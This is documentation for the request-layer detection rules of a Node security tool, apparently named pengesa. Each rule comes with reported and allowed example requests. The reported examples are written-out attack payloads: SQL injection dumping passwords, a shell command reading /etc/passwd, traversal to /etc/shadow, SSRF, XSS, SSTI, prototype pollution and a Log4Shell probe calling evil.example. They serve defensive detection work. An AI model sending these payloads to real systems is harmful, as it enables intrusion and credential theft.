# `.request` rules: a value that looks like an attack

A value in the request looks like an attack. That is all these rules know: they read the text
before your app runs, and do not see what the app does with it. The same words are an attack
in one place and a question on a forum in another.

**If you are here because of an alert: nothing was broken into, as far as this event says.**
Look for an event of the same request whose id ends in `.sink`. That one means the value
reached a query, a command, a file or a connection, and changed it.

- **With a `.sink` event:** follow the page of that rule, now.
- **Without one:** the value did no harm at a call that pengesa checks. Look at who sent it,
  and at what else they tried.

On a Node server these rules read the address, the headers and the cookies. They do not read
the body yet: there, only the check at the call sees it.

## Leave them on report

They are [false alarms by nature](../limits.md#the-request-layer-only-flags) wherever people
write text. Do not set them to `block` on a route that takes prose or code. To stop an attack,
turn on the `.sink` rule.

Where one is noisy, silence that rule on that route:

```js config
allow: [{ path: '/forum/**', rules: ['sqli.request', 'xss.request'] }],
```

On a route that never takes free text, you can refuse. This is for the whole app:

```js config
rules: { 'jndi.request': 'block' },
```

And back:

```js config
rules: { 'jndi.request': 'monitor' },
```

## `sqli.request`: looks like SQL injection

```text reported sqli-a-003
GET /search?q=' UNION SELECT username, password FROM users --
```

A question about SQL is reported too, and is not an attack:

```text reported sqli-b-013
GET /search?q=How do I write SELECT name FROM users WHERE id = 1 safely?
```

Text with SQL words in it is not:

```text allowed sqli-b-009
GET /search?q=Drop the table reservations after 9pm; delete the old ones
```

The rule that decides is [`sqli.sink`](sqli.sink.md).

## `nosqli.request`: a MongoDB operator in a field

```text reported nosqli-a-008
GET /login?username=admin&password[$ne]=x
```

A dollar in the text is not one in the name of a field:

```text allowed nosqli-b-004
POST /api/items

{"price": "$5"}
```

The rule that decides is [`nosqli.sink`](nosqli.sink.md).

## `shell.request`: looks like a shell command

```text reported shell-a-001
GET /tools/ping?host=8.8.8.8; cat /etc/passwd
```

```text allowed shell-b-011
GET /tools/run?name=hello world
```

The rule that decides is [`shell.sink`](shell.sink.md).

## `code.request`: looks like JavaScript code

```text reported code-a-010
GET /calc?expr=process.mainModule.require("fs").readdirSync("/")
```

```text allowed code-b-004
GET /render?name=a;b|c&d
```

The rule that decides is [`code.sink`](code.sink.md).

## `path.request`: looks like path traversal

```text reported path-a-002
GET /download?file=../../../../etc/shadow
```

```text allowed path-b-006
GET /download?file=..hidden
```

The rule that decides is [`path.sink`](path.sink.md).

## `ssrf.request`: an address inside a network

```text reported ssrf-a-002
GET /fetch?url=http://localhost:8080/admin
```

```text allowed ssrf-b-001
GET /fetch?url=https://example.com/image.png
```

The rule that decides is [`ssrf.sink`](ssrf.sink.md).

## `xss.request`: looks like cross-site scripting

```text reported xss-a-002
GET /search?q=<img src=x onerror=alert(1)>
```

```text allowed xss-b-002
GET /search?q=a < b and b > c
```

**There is no check behind this one.** pengesa does not read the pages your app sends, so an
event is worth a look at the page: does the value come out as text? React, Vue and most
template engines write it as text by themselves. `dangerouslySetInnerHTML`, `v-html` and
their kind do not. A [content security policy](https://developer.mozilla.org/en-US/docs/Web/HTTP/Guides/CSP)
is the second wall.

## `ssti.request`: a template expression

```text reported ssti-a-001
GET /greet?name={{7*7}}
```

```text allowed ssti-b-005
POST /api/notes

{"text": "a{b}c"}
```

**There is no check behind this one.** Find out whether a template is built from request
values. Pass them to the template as data, and never put them in its source.

## `jndi.request`: a Log4Shell probe

```text reported jndi-a-001
GET /search?q=${jndi:ldap://evil.example/a}
```

```text allowed jndi-b-001
GET /search?q=${HOME}
```

Node does not know JNDI, so your app is not the target. A Java service that receives your logs
can be: check that its Log4j has the fix for
[CVE-2021-44228](https://logging.apache.org/security.html).

## `proto.pollution`: a field that reaches every object

```text reported proto-a-004
GET /api?__proto__[isAdmin]=true
```

```text allowed proto-b-012
GET /api?constructor=x
```

**There is no check behind this one.** Look for code that copies a request into an object, a
deep merge for example. Accept known fields only, with a schema, or refuse `__proto__`,
`constructor` and `prototype` as names.
